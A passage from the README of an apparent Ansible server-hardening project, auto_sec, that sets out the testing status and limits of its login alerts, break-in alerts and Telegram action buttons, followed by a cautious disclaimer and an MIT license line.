  GitHub's Ubuntu 22.04 and 24.04 VMs. On one real server already in
  use, 0.4's SSH step ran, and so did a full 0.6 run, which changed
  nothing there.
- **Login alerts (0.7) are new.** They are tested in a lab, without
  root: the login hook, the real `pam_exec.so` of Ubuntu 22.04 and 24.04
  and Debian 12 and 13, the real `pam-auth-update` of those four and of
  Ubuntu 26.04, and the role's own task files with a real sender and the
  real undo script. Their live tests ran on GitHub's Ubuntu 22.04 and
  24.04 VMs: the install under the undo, real logins (keys, passwords,
  `su`, `sudo`, a console login), a hook that hangs, a stopped sender
  and removal. On one real Ubuntu 24.04 server already in use, a full
  run installed them, and a real console login sent its message.
  Debian 12 and 13 ran in the lab only. Ubuntu 26.04's
  `pam_exec.so` could not be loaded in the lab. Its `timeout` is a new
  program (uutils): it ends a hanging hook after 1 second too, but not a
  process the hook started (the hook starts none).
- Login alerts tell you about a login. They do not stop one. If the
  server cannot reach Telegram, no message can tell you so, and whoever
  is root on the server can switch them off.
- **Break-in alerts (0.8) are new.** Their lab tests run without root:
  the watcher's logic on made-up kernel data and lab trees, the rule
  that hides passwords, the sender, and the role's task files against
  lab trees on ansible-core 2.16 and the current one. In that lab the
  kernel part cannot run (it needs root), so the role's tests use a
  stand-in for the kernel probe and never start the watcher. The real
  watcher ran as root on GitHub's Ubuntu 22.04 and 24.04 test machines
  (the job `breakin-live`: kernels 6.8 and 7.0, systemd 249 and 255,
  Python 3.10 and 3.12): the way up from 0.7.0, a test web app with a
  hole that runs an intruder's commands, the watched places, a login
  that looks around, a killed and a stopped watcher, and both removals.
  Those machines are new and live for minutes. On one real Ubuntu 24.04
  server already in use (kernel 6.8, with 0.7's login alerts on it) the
  plan, a check run and the real install ran: the kernel probe passed,
  the watcher started, and the run's test message and the watcher's
  first message were sent. Its learning time was not over when this was
  written. A "something new" message, a reboot and months of running
  have not been seen on a real server yet. Debian was not tried.
- Break-in alerts notice a break-in after its first command, not before,
  and they do not stop it. Their other limits are listed in
  [The limits, said plainly](#the-limits-said-plainly).
- **The buttons (0.9) are new.** Their lab tests run without root: the
  sender's records and buttons; the listener against a pretend Telegram
  on the test machine (who may press, the two taps, Telegram's error
  answers); the acting program with stand-ins for every tool that acts
  (`systemctl`, `loginctl`, `fail2ban-client`) on key files of many
  shapes; and the role's task files against lab trees on ansible-core
  2.16 and the current one, with a real listener. In that lab nothing
  is really stopped, ended or blocked. A live test does it for real on
  GitHub's runners (Ubuntu 22.04 and 24.04, the CI job `buttons-live`):
  a real SSH login is ended, its key locked and its address blocked by
  the real fail2ban, a real service is stopped, and a probe runs inside
  the listener's limits and says what it can do there. Telegram itself
  is a stand-in on the runner in every test. On one real Ubuntu 24.04
  server already in use (systemd 255, with 0.8's alerts on it) the
  plan, a check run and the real install ran, and the listener talks
  to the real Telegram there. That first run showed what no test
  machine had: a folder of the kernel that a server which has run for
  a while has mounted under `/proc`. The listener's limits were changed
  for it (SECURITY.md has the story), and the live test mounts that
  folder first now. One button was pressed there for real, "Lock this
  key" with its second tap, under the alert for a key made for the
  test: the key's line became a comment, and root's own key file was
  left as it was. "Not me" and "Stop" were not pressed on a real
  server, and nothing was tried on Debian.
- A button acts after you saw the message and pressed. It ends what is
  still running and undoes nothing. A wrong press on your own login
  locks your own key. The other limits are listed under
  [Buttons (0.9)](#buttons-09).
- The journal reader reads log lines, and parts of a log line are text
  that a client chose (a user name, a host name). auto_sec reads only
  lines whose program the journal itself recorded, matches them
  strictly, and sends no text it cannot place. A new OpenSSH or sudo
  release can change a line; then a login is still reported by the
  login hook, and the message says that the journal reader missed it.
- Old 0.1–0.5 detectors
  ([#18](https://github.com/pythonistastic/auto_sec/issues/18)) in alert
  mode keep firing on every run until you remove them.
- Turning ufw on (new servers) was checked in a lab, against the ufw
  code of Ubuntu 22.04 and 24.04 and Debian 12 and 13, and on GitHub's
  Ubuntu 24.04 VM; never on a real server yet. ufw applies its own kernel settings at every start,
  and those stay after an undo until the next reboot (the plan lists
  them).
- needrestart is held back during auto_sec's installs, so services that
  use replaced libraries are restarted at your next apt run (on Ubuntu
  24.04 that is the nightly automatic update), as they would be without
  auto_sec.
- The sudo check does not see rules from LDAP/sssd, Runas aliases or
  `ALL` user lists. A line with a netgroup (`+name`) counts as naming
  the account, so `create` stops there.
- In local mode, SSH login rules cannot be tightened and ufw is not
  turned on (see
  [Local mode](#local-mode-running-on-the-server-itself)).
- High mode keeps the SSH port visible.
- The key test only proves the path Ansible uses: your key, from your
  IP. Other tools, such as VS Code on Windows, can still break in
  stage 2. Test them yourself before you tighten.
- Debian 12 and 13 are tested in CI only: their real OpenSSH, fail2ban
  and unattended-upgrades packages are checked without root. There has
  been no live run on Debian yet.
- The boot-time undo after a reboot was tried once on a real server, for
  an SSH change (0.4.0). Its ufw part is lab-only so far. The
  [CHANGELOG](CHANGELOG.md) lists what is not proven yet.
- A fail2ban jail you add later without its own `maxretry`, `findtime`
  or `bantime` uses auto_sec's `[DEFAULT]` values (`fail2ban_defaults`).
  The run checks your jails only while it runs.
- Keys deleted by versions 0.1–0.3 cannot be recovered.
- The checks read data from the server (`sshd`, `systemctl`, `ss`,
  `/proc`, the journal). They guard against mistakes, not against a
  server that is already compromised.

## Disclaimer

auto_sec is **a personal research project**, provided as-is, with **no
warranty of any kind** (see [LICENSE](LICENSE)). It is **not a fully
working or production service**, it is not certified, and it does not
promise complete security. It cannot make any server "unhackable".

- It automates a set of well-understood hardening steps, carefully and
  with checks. It is a starting point to study and adapt, not a finished
  security product.
- **Do your own research.** Understand your own threat model, read what
  the playbook changes before you run it (the plan helps), and keep your
  OS and application dependencies patched. No tool replaces that.
- **Test first.** Try it on a throwaway server before touching anything
  you care about, and keep break-glass access (provider console, a
  whitelisted IP) until you're confident.
- Earlier versions shipped detectors that did not work as documented
  (#18). Treat any claim here as something to check, not something to
  rely on.
- You are responsible for how you deploy and operate this on your own
  systems.

For an account of what doesn't work, what's unsolved, and what's
shipped-but-unproven, read the
[development retrospective](docs/RETROSPECTIVE.md).

Found a weakness in the playbook itself? Please open a private security
advisory (see [SECURITY.md](SECURITY.md)).

## License

MIT — see [LICENSE](LICENSE).
